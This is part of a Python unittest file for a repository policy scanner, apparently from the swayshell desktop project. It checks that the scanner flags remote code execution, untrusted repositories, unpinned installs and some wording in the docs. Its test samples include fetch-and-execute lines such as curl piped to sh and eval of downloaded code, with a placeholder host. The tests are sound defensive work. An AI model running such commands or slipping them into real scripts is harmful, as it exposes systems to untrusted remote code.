                       "urlretrieve(u, f); os.system(f)", "eval(requests.get(u).text)",
                       'subprocess.run(["sh", urlretrieve(u)[0]])', "exec(urllib.request.urlopen(u).read())"):
            self.assertTrue(list(line_findings("shell/x.py", sample)), sample)
        for sample in ("data = urlopen(url).read()", 'subprocess.run(["sha256sum", f])',
                       "payload = json.loads(urlopen(u).read())", "exec(code)", "os.system('ls')"):
            self.assertEqual([], list(line_findings("shell/x.py", sample)), sample)
        # The same text in a shell script or a document is not Python.
        self.assertEqual([], [item for item in line_findings("scripts/x.sh", "exec(urlopen(u).read())")])

    def test_python_download_followed_by_an_execution_in_the_next_lines(self):
        text = ("import os, urllib.request\n"
                "urllib.request.urlretrieve(url, path)\n"
                "os.chmod(path, 0o755)\n"
                "os.system(path)\n")
        self.assertEqual([(1, "download executed from Python"), (2, "download executed from Python")],
                         list(python_download_findings("lib/swayshell/x.py", logical_lines(text))))
        far = "urlretrieve(url, path)\n" + "x = 1\n" * PY_WINDOW + "os.system(path)\n"
        self.assertEqual([], list(python_download_findings("lib/swayshell/x.py", logical_lines(far))))
        self.assertEqual([], list(python_download_findings("scripts/x.sh", logical_lines(text))))
        only_download = "data = urlopen(url).read()\nresult = json.loads(data)\n"
        self.assertEqual([], list(python_download_findings("lib/swayshell/x.py", logical_lines(only_download))))

    def test_comparisons_with_windows_macos_and_desktops_in_more_phrasings(self):
        for sample in ("parecido a Windows", "parecida a la de Windows", "resembles Windows", "resembling macOS",
                       "a la Windows", "lo mismo que Windows", "como hace Windows", "como lo hace macOS",
                       "like the one in Windows", "like the way Windows does", "reminiscent of KDE Plasma",
                       "Windows 7", "Windows XP", "Windows Vista", "Windows 8.1", "Windows-11", "W11", "OS X",
                       "the Mac", "Macintosh", "Windows taskbar", "Windows Start menu", "barra de tareas de Windows",
                       "menú Inicio de Windows", "botón de inicio de Windows", "KDE Plasma", "GNOME Shell",
                       "similar a KDE Plasma", "parecido a GNOME Shell", "parecido a Hyprland", "as in Hyprland",
                       "semejante a Windows", "para quien llega de Windows", "usuarios que vienen de Windows",
                       "coming from Windows", "people switching from Windows", "à la macOS"):
            self.assertTrue(list(line_findings("docs/x.md", sample)), sample)

    def test_windows_programs_and_neighbours_of_the_new_phrases_are_not_comparisons(self):
        for sample in ("Programas de Windows (.exe) con Wine", "Run the .exe with Wine or Proton",
                       "Needs the Windows VM", "Se abre la máquina virtual de Windows", "the MAC address",
                       "una vez a la semana", "se mueve a la derecha", "tipo de archivo", "va a la ventana",
                       "Copy files from Windows to the shared folder", "Windows-only program",
                       "Download the Windows ISO", "moving the windows", "Hyprland.conf is not read",
                       "para quien llega por primera vez", "windows 7 times", "OSX_HELPER and BIOS X",
                       "the Macro", "el MAC de la tarjeta", "W1100 is a model", "resembles a window"):
            self.assertEqual([], list(line_findings("docs/x.md", sample)), sample)

    def test_comparisons_with_any_other_system_in_every_phrasing(self):
        for sample in ("con el estilo de Windows", "basado en Windows", "se parece a Windows",
                       "a diferencia de Windows", "mejor que en Windows", "compared to GNOME",
                       "para usuarios de Windows", "como en Ubuntu", "like ChromeOS", "como el Finder",
                       "al estilo de Apple", "como en WINDOWS", "Windows y GNOME lo hace así",
                       "Windows lo hace así", "macOS hace lo mismo", "Windows does it this way",
                       "unlike macOS", "versus KDE", "instead of GNOME", "in contrast to Windows",
                       "as opposed to Windows", "frente a Windows", "en lugar de macOS", "better than macOS",
                       "users of Windows", "diferente de Windows", "equivalente a macOS", "same as Windows",
                       "en comparación con Windows", "based on Android", "similar a Debian", "como en iOS",
                       "Windows y macOS", "Windows/macOS", "GNOME or KDE", "Ubuntu, Debian", "Apple-style",
                       "ChromeOS-like", "Android-inspired", "como en el Spotlight"):
            self.assertTrue(list(line_findings("docs/x.md", sample)), sample)

    def test_other_system_names_that_are_not_comparisons(self):
        for sample in ("Programas de Windows (.exe) con Wine", "Run the .exe with Proton", "icono de Windows",
                       "máquina virtual de Windows", "Windows virtual machine", "Windows-only program",
                       "like windows in the taskbar", "Copy files from Windows to the shared folder",
                       "Windows does not start", "Windows or Linux", "the Windows ISO", "ubuntu-latest",
                       "apple-touch-icon.png", "android-chrome-192x192.png", "Debian packages are not used",
                       "Apple and oranges", "the Finder window", "like Macros", "GNOME and Linux"):
            self.assertEqual([], list(line_findings("docs/x.md", sample)), sample)

    def test_swayfx_commands_and_keys_of_the_effects(self):
        for sample in ("blur enable", "blur disable", "blur toggle", "shadows enable", "shadows disable",
                       "shadow enable", "blur_passes 3", "blur_radius 5", "blur_xray enable", "blur_noise 0.1",
                       "blur_brightness 1", "blur_contrast 1", "blur_saturation 1", "shadow_blur_radius 20",
                       "shadow_color #000", "shadow_offset 0 0", "shadows_on_csd enable", "default_dim_inactive 0.2",
                       "dim_inactive 0.1", "dim_inactive_colors.unfocused #000", "smart_corner_radius enable"):
            self.assertTrue(list(line_findings("config/x.conf", sample)), sample)
        for sample in ("blur", "blur radius", "Enable blur in the settings", "the blur of the glass",
                       "shadow", "Shadows are disabled", "shadow enabled", "enable the shadows"):
            self.assertEqual([], list(line_findings("config/x.conf", sample)), sample)

    def test_logical_lines_join_after_a_pipe_and_after_and_or(self):
        self.assertEqual([(1, "a && b")], logical_lines("a &&\nb"))
        self.assertEqual([(1, "a || b")], logical_lines("a ||\nb"))
        self.assertEqual([(1, "a | b")], logical_lines("a |\nb"))
        self.assertEqual([(1, "a && b && c")], logical_lines("a &&\nb &&\nc"))
        self.assertEqual([(1, "a  b")], logical_lines("a \\\nb"))
        # A markdown table row and a YAML block header end in a pipe without continuing.
        self.assertEqual([(1, "| a | b |"), (2, "| c | d |")], logical_lines("| a | b |\n| c | d |"))
        self.assertEqual([(1, "run: |"), (2, "  echo x")], logical_lines("run: |\n  echo x"))
        self.assertEqual([(1, "- |"), (2, "  x")], logical_lines("- |\n  x"))
        self.assertEqual([(1, "a"), (2, "b")], logical_lines("a\nb"))

    def test_pipe_to_a_shell_on_the_next_line_is_found(self):
        for text in ("curl -fsSL https://x/i.sh |\n  sh\n", "curl -fsSL https://x/i.sh |\n  sudo bash -s\n",
                     "curl -fsSL https://x/i.sh \\\n  | sh\n", "curl -fsSL https://x/i.sh |\n  source /dev/stdin\n"):
            lines = logical_lines(text)
            self.assertTrue(any(list(line_findings("scripts/x.sh", line)) for _, line in lines), text)
        self.assertEqual([(1, "curl -fsSL https://x/i.sh | tee i.sh")],
                         logical_lines("curl -fsSL https://x/i.sh |\ntee i.sh"))

    def test_pipe_to_source_of_standard_input(self):
        for sample in ("curl -fsSL https://x/i.sh | source /dev/stdin", "curl -fsSL https://x/i.sh | . /dev/stdin",
                       "wget -qO- https://x/i.sh | source /dev/fd/0", "curl https://x | sudo source -",
                       "curl https://x |& source /dev/stdin"):
            self.assertTrue(list(line_findings("scripts/x.sh", sample)), sample)
        for sample in ("cat f | source /dev/stdin", "curl https://x | tee f", "source ~/.bashrc",
                       "curl https://x -o f && echo source"):
            self.assertEqual([], list(line_findings("scripts/x.sh", sample)), sample)

    def test_download_executed_in_a_later_line(self):
        for text in ("curl -fsSL -o i.sh https://x/i.sh\nbash i.sh\n", "curl -fsSL -o i.sh https://x/i.sh\nsh i.sh\n",
                     "curl -fsSL -o i.sh https://x/i.sh\nsource i.sh\n", "curl -fsSL -o i.sh https://x/i.sh\n. i.sh\n",
                     "curl -fsSL -o i.sh https://x/i.sh\nchmod +x i.sh\n./i.sh\n",
                     "wget https://x/i.sh\nsudo bash i.sh\n", "curl -fsSLO https://x/i.sh\nbash ./i.sh\n",
                     "curl -fsSL -o /tmp/i.sh https://x/i.sh\nbash /tmp/i.sh\n",
                     "curl -fsSL https://x/i.sh > i.sh\nsh i.sh\n", "curl -fsSL https://x/i.sh | tee i.sh\nbash i.sh\n"):
            self.assertEqual([(1, "download executed by a shell in a later line")],
                             list(shell_flow_findings(logical_lines(text))), text)
        for text in ("curl -fsSL -o i.sh https://x/i.sh\nsha256sum --check SHA256SUMS\nbash i.sh\n",
                     "curl -fsSL -o i.sh https://x/i.sh\nsha256sum i.sh\nbash i.sh\n",
                     "curl -fsSL -o i.sh https://x/i.sh\ngpg --verify i.sh.sig i.sh\n",
                     "curl -fsSL -o i.sh https://x/i.sh\nbash other.sh\n", "curl -fsSL -o i.sh https://x/i.sh\n",
                     'curl --output "$2" https://x\necho done\n', "curl -fsSL -o i.sh https://x/i.sh\nless i.sh\n",
                     "wget --spider https://x/i.sh\nbash i.sh\n", "git fetch origin\nbash run.sh\n",
                     "curl -fsSL -o i.sh https://x/i.sh\ncat i.sh\nbash x-i.sh\n"):
            self.assertEqual([], list(shell_flow_findings(logical_lines(text))), text)
        far = "curl -fsSL -o i.sh https://x/i.sh\n" + "x=1\n" * (SHELL_WINDOW + 1) + "bash i.sh\n"
        self.assertEqual([], list(shell_flow_findings(logical_lines(far))))
        # Download and run joined by `&&` on the next line is one logical line: the line detector finds it.
        joined = logical_lines("curl -fsSL -o i.sh https://x/i.sh &&\nbash -e i.sh\n")
        self.assertEqual(1, len(joined))
        self.assertTrue(list(line_findings("scripts/x.sh", joined[0][1])))

    def test_documented_verified_install_flow_is_not_a_finding(self):
        text = ('curl -fsSLo "swayshell-$release.tar.gz" "https://x/swayshell-$release.tar.gz"\n'
                'curl -fsSLo SHA256SUMS "https://x/SHA256SUMS"\n'
                'sha256sum --check SHA256SUMS &&\n'
                '  tar -xzf "swayshell-$release.tar.gz" &&\n'
                '  bash swayshell/scripts/bootstrap.sh --release\n')
        self.assertEqual([], list(shell_flow_findings(logical_lines(text))))
        for number, line in logical_lines(text):
            self.assertEqual([], list(line_findings("docs/INSTALACION.md", line)), line)

    def test_download_stored_in_a_variable_and_executed(self):
        for text in ('script=$(curl -fsSL https://x/i.sh)\neval "$script"\n',
                     'script="$(curl -fsSL https://x/i.sh)"\nsh -c "$script"\n',
                     'script=$(wget -qO- https://x/i.sh)\nsource "$script"\n',
                     'script=$(curl -fsSL https://x/i.sh); eval "$script"\n',
                     'script=$(curl -fsSL https://x/i.sh)\necho "$script" | sh\n',
                     'script=$(curl -fsSL https://x/i.sh)\nbash <<< "$script"\n',
                     'script=$(curl -fsSL https://x/i.sh)\nbash -c "${script}"\n',
                     'script=$(curl -fsSL https://x/i.sh)\nsudo bash -c "$script"\n'):
            self.assertEqual([(1, "download stored in a variable and executed")],
                             list(shell_flow_findings(logical_lines(text))), text)
        for text in ('version=$(curl -fsSL https://x/version)\necho "$version"\n',
                     'version=$(curl -fsSL https://x/version)\nprintf "%s\\n" "$version"\n',
                     'script=$(curl -fsSL https://x/i.sh)\neval "$other"\n',
                     'script=$(curl -fsSL https://x/i.sh)\necho "$script" | tee f\n',
                     'script=$(ls)\neval "$script"\n'):
            self.assertEqual([], list(shell_flow_findings(logical_lines(text))), text)

    def test_cloned_third_party_repository_executed(self):
        for text in ("git clone https://github.com/someone/tool.git && ./install.sh\n",
                     "git clone https://github.com/someone/tool.git\ncd tool\n./install.sh\n",
                     "git clone --depth 1 https://github.com/someone/tool.git tool && bash tool/install.sh\n",
                     "git clone git@github.com:someone/tool.git\nmake\n",
                     "git clone https://github.com/someone/tool.git ~/tool && ~/tool/install.sh\n",
                     "git clone https://github.com/someone/tool.git\nsudo sh tool/setup.sh\n"):
            self.assertEqual([(1, "cloned third-party repository executed by a shell")],
                             list(shell_flow_findings(logical_lines(text))), text)
        for text in (("git clone --depth 1 https://github.com/gsus67/swayshell.git ~/.local/share/swayshell-src"
                      " && ~/.local/share/swayshell-src/scripts/install.sh\n"),
                     "git clone https://github.com/gsus67/swayshell ~/src\n~/src/scripts/install.sh\n",
                     "git clone https://github.com/someone/tool.git\ncd tool\n", "git pull && ./install.sh\n",
                     "git clone https://github.com/someone/tool.git\necho done\n"):
            self.assertEqual([], list(shell_flow_findings(logical_lines(text))), text)

    def test_repository_files_written_without_a_downloader(self):
        for sample in ("tee /etc/yum.repos.d/x.repo", "echo x | sudo tee /etc/yum.repos.d/x.repo",
                       "cat x > /etc/yum.repos.d/x.repo", "cp x.repo /etc/yum.repos.d/",
                       "sudo install -m 644 x.repo /etc/yum.repos.d/", "mv x.repo /etc/yum.repos.d/",
                       'Path("/etc/yum.repos.d/x.repo").write_text(text)', 'open("x.repo", "w")',
                       "printf '%s' \"$body\" >> /etc/yum.repos.d/x.repo"):
            self.assertTrue(list(line_findings("scripts/x.sh", sample)), sample)
        for sample in ("ls /etc/yum.repos.d", "cat /etc/yum.repos.d/fedora.repo | grep x", "grep -r x /etc/yum.repos.d",
                       "sudo tee /etc/sysctl.d/x.conf", 'open("/etc/yum.repos.d/x.repo")', "rm x.repo"):
            self.assertEqual([], list(line_findings("scripts/x.sh", sample)), sample)

    def test_repositories_enabled_with_config_manager_flags(self):
        for sample in ("dnf config-manager --set-enabled evil", "dnf5 config-manager --set-enabled evil-repo",
                       "yum-config-manager --enable evil", "dnf --enablerepo=evil install foo",
                       "dnf config-manager addrepo --from-repofile=https://x/x.repo",
                       "dnf5 config-manager addrepo --from-repofile=https://x/x.repo",
                       "dnf config-manager --add-repo https://x/x.repo", "sudo dnf config-manager --set-enabled copr:x"):
            self.assertTrue(list(line_findings("scripts/x.sh", sample)), sample)
        for sample in ("dnf config-manager --set-enabled fedora-cisco-openh264",
                       "dnf config-manager --set-enabled updates-testing", "dnf --enablerepo=updates-testing install foo",
                       "dnf config-manager --set-disabled evil", "dnf repolist --enabled", "dnf config-manager --dump"):
            self.assertEqual([], list(line_findings("scripts/x.sh", sample)), sample)

    def test_only_the_pinned_ci_pip_install_is_approved(self):
        workflow = ".github/workflows/security.yml"
        pip = '"$RUNNER_TEMP/ruff-venv/bin/pip" install --disable-pip-version-check '
        self.assertEqual([], list(line_findings(workflow, "          " + pip + "ruff==0.17.7")))
        for name, sample in ((workflow, pip + "ruff"),
                             (workflow, pip + "ruff>=0.17.7"),
                             (workflow, pip + "ruff==0.*"),
                             (workflow, pip + "ruff==0.17.7 requests"),
                             (workflow, pip + "ruff==0.17.7 && pip install requests"),
                             (workflow, pip + "--index-url https://x/simple ruff==0.17.7"),
                             (workflow, "pip install ruff==0.17.7"),
                             ("scripts/install.sh", pip + "ruff==0.17.7"),
                             ("scripts/x.sh", pip + "ruff==0.17.7")):
            self.assertTrue(list(line_findings(name, sample)), (name, sample))

    def test_more_language_package_managers(self):
        for sample in ("pip install ruff", "pip3 install ruff", "pipx install ruff", "python3 -m pip install ruff",
                       "pip install --upgrade ruff==0.17.7", "gem install rails", "sudo gem install rails",
                       "go install example.com/x@latest", "go get example.com/x", "snap install code --classic",
                       "sudo snap install code", "brew install jq", "pipx install --user ruff"):
            self.assertTrue(list(line_findings("scripts/x.sh", sample)), sample)
        for sample in ("pip list", "pip --version", "go build ./...", "go to the menu and install it",
                       "snap list", "brew --version", "gem list", "let's go and install it", "the snap in the window",
                       "pipx list", "go run main.go"):
            self.assertEqual([], list(line_findings("scripts/x.sh", sample)), sample)

    def test_install_script_accepts_ufw_only_after_the_arch_guard(self):
        text = (ROOT / "scripts/install.sh").read_text(encoding="utf-8", errors="replace")
        ufw_lines = [line for line in text.splitlines() if "ufw" in line and "firewall-cmd" in line]
        self.assertTrue(ufw_lines)
        for line in ufw_lines:
            self.assertIn("is_arch", line)
            self.assertLess(line.index("is_arch"), line.index("ufw"))
            self.assertNotIn("|| has_command ufw", line)

    def test_distribution_code_outside_the_exceptions_is_found(self):
        samples = ("sudo pacman -Syu", "sudo apt install x", "apt-get update", "dpkg -i x.deb", "ufw allow 22",
                   "yay -S x", "paru -Syu", "makepkg -si", "paccache -r", "/usr/bin/pacman-conf", "PACMAN = x",
                   'subprocess.run(["apt", "update"])')
        for name in ("shell/x.py", "lib/swayshell/y.py", "scripts/z.sh", "shell/core/X.qml", "shell/core/x.js",
                     "bin/swayshellctl"):
            for sample in samples:
                self.assertTrue(list(line_findings(name, sample)), (name, sample))

    def test_distribution_words_need_whole_word_and_code_files(self):
        for sample in ("adapt the layout", "chapter", "pacmanager", "aptitude", "UFW_CONF_PATH", "ufw_rules",
                       "const payload = 1", "yayoi", "captured"):
            self.assertEqual([], list(line_findings("shell/x.js", sample)), sample)
        # Documentation and translations explain the supported distributions: not code, not scanned.
        for name in ("docs/STARTMENU.md", "i18n/en.json", "README.md", "config/x.conf"):
            self.assertEqual([], list(line_findings(name, "pacman -Syu; apt update; ufw allow")), name)

    def test_distribution_exceptions_are_exact_per_file_and_word(self):
        allowed = (("scripts/install.sh", "is_arch && has_command pacman"),
                   ("scripts/install.sh", "has_command ufw"),
                   ("shell/modules/startmenu/cleanup.py", 'PACMAN = Path("/usr/bin/pacman")'),
                   ("shell/modules/startmenu/cleanup.py", 'PACCACHE = Path("/usr/bin/paccache")'),
                   (self.MAINTENANCE, 'AUR_HELPERS = ("/usr/bin/paru", "/usr/bin/yay")'),
                   (self.MAINTENANCE, 'PACMAN_CONF = "/usr/bin/pacman-conf"'),
                   (self.MAINTENANCE, 'MAKEPKG = "/usr/bin/makepkg"'),
                   ("lib/swayshell/firewall.py", '"ufw": first_executable(UFW_PATHS, exists),'),
                   ("shell/core/FirewallView.qml", 'backend === "ufw"'))
        for name, sample in allowed:
            self.assertEqual([], list(line_findings(name, sample)), (name, sample))
        denied = (("scripts/install.sh", "apt-get install x"),
                  ("shell/modules/startmenu/cleanup.py", "yay -S x"),
                  ("shell/modules/startmenu/cleanup.py", "ufw allow 22"),
                  (self.MAINTENANCE, "ufw allow 22"), (self.MAINTENANCE, "apt install x"),
                  (self.MAINTENANCE, "paccache -r"), ("lib/swayshell/firewall.py", "pacman -Syu"),
                  ("shell/core/FirewallView.qml", "pacman -Syu"),
                  ("shell/modules/about/system_details.py", "paccache -r"),
                  ("lib/swayshell/system_information.py", "apt update"))
        for name, sample in denied:
            self.assertTrue(list(line_findings(name, sample)), (name, sample))

    def test_distribution_guard_must_stay_in_approved_files(self):
        self.assertIsNotNone(arch_guard_finding("scripts/install.sh", "has_command pacman && pacman -S x"))
        self.assertIsNotNone(arch_guard_finding(self.MAINTENANCE, 'return [SUDO, "--", PACMAN, "-Syu"]'))
        self.assertIsNone(arch_guard_finding("scripts/install.sh", "is_arch && has_command pacman"))
        self.assertIsNone(arch_guard_finding(self.MAINTENANCE, 'if system == "arch": PACMAN'))
        self.assertIsNone(arch_guard_finding(self.MAINTENANCE, "no other distribution tool here"))
        self.assertIsNone(arch_guard_finding("docs/x.md", "pacman"))  # not an approved file: line rules decide

    def test_distribution_exceptions_match_the_real_files(self):
        # The approved list stays exact: every word is really used by its file (no stale or wider
        # exception) and the file still carries a guard marker.
        for name, (words, markers) in APPROVED_ARCH_CODE.items():
            text = (ROOT / name).read_text(encoding="utf-8", errors="replace")
            used = {match.group(1).lower() for match in ARCH_TOOL.finditer(text)}
            self.assertEqual(set(words), used, name)
            self.assertTrue(any(marker in text for marker in markers), (name, markers))
            self.assertIsNone(arch_guard_finding(name, text), name)

    def test_non_utf8_files_are_not_skipped(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "binary.conf"
            path.write_bytes(b"layer_effects \xff blur enable\n")
            lines = read_logical_lines(path)
            self.assertEqual(1, len(lines))
            self.assertTrue(list(line_findings("config/x.conf", lines[0][1])), lines)


if __name__ == "__main__":
    unittest.main()
